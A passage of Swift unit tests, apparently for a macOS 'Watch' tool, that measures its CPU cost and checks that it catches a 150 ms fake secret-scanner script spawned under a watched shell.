        print(String(format: "watch: %.2f ms CPU per cycle, %.3f%% of one core at one cycle per 2 s (%d processes)", perCycle * 1000, percent, scanner.table.count))
        XCTAssertLessThan(percent, 1)

        // The burst scan after a fork is the process half only.
        let burstStart = cpu()
        for _ in 0..<rounds { _ = scanner.scan(enabled: { _ in true }) }
        print(String(format: "watch: %.2f ms CPU per process-only scan", (cpu() - burstStart) / Double(rounds) * 1000))
    }
}

/// The real process source and kqueue: a 150 ms program started by a watched shell is still caught,
/// though the regular scan runs only every 2 s. At 50 ms it was missed about 1 run in 8 on a busy
/// machine: the extra scan is best effort, and the test asserts what Watch promises, not a race.
final class WatchBurstTests: XCTestCase {
    final class Collect: WatchNotifier {
        var posts: [String] = []
        let lock = NSLock()
        func post(title: String, body: String) { lock.withLock { posts.append(body) } }
    }

    struct NoWindows: WatchWindowSource {
        func windows() -> [(number: Int, pid: Int32)] { [] }
        func hasSecureField(pid: Int32) -> Bool { false }
        func bundleID(pid: Int32) -> String? { nil }
        var canInspect: Bool { true }
    }

    struct NoCommands: WatchCommandRunner {
        func run(_ path: String, _ args: [String]) -> (status: Int32, output: String)? { nil }
    }

    func testShortLivedScannerUnderAWatchedShell() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("watch-burst-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        // A name only test builds know: a real scanner name here would set off Jan's installed Watch.
        let fake = dir.appendingPathComponent(WatchRules.selfTestScanner).path
        // A script, so its process is /bin/sh running …/gitleaks (as python runs detect-secrets).
        try "#!/bin/sh\n/bin/sleep \"$1\"\n".write(toFile: fake, atomically: true, encoding: .utf8)
        chmod(fake, 0o755)

        let notifier = Collect()
        let watcher = Watcher(paths: WatchPaths(folder: dir.path), windows: NoWindows(), runner: NoCommands(),
                              notifier: notifier, home: dir.path) { _ in }
        watcher.start()
        var pid: pid_t = 0
        let args = ["/bin/sh", "-c", "sleep 3; '\(fake)' 0.15; sleep 0.5"]
        let argv: [UnsafeMutablePointer<CChar>?] = args.map { strdup($0) } + [nil]
        XCTAssertEqual(posix_spawn(&pid, "/bin/sh", nil, nil, argv, environ), 0)
        var status: Int32 = 0
        waitpid(pid, &status, 0)
        usleep(300_000)
        let posts = notifier.lock.withLock { notifier.posts }
        XCTAssertTrue(posts.contains { $0.contains(WatchRules.selfTestScanner) }, "\(posts)")
    }
}
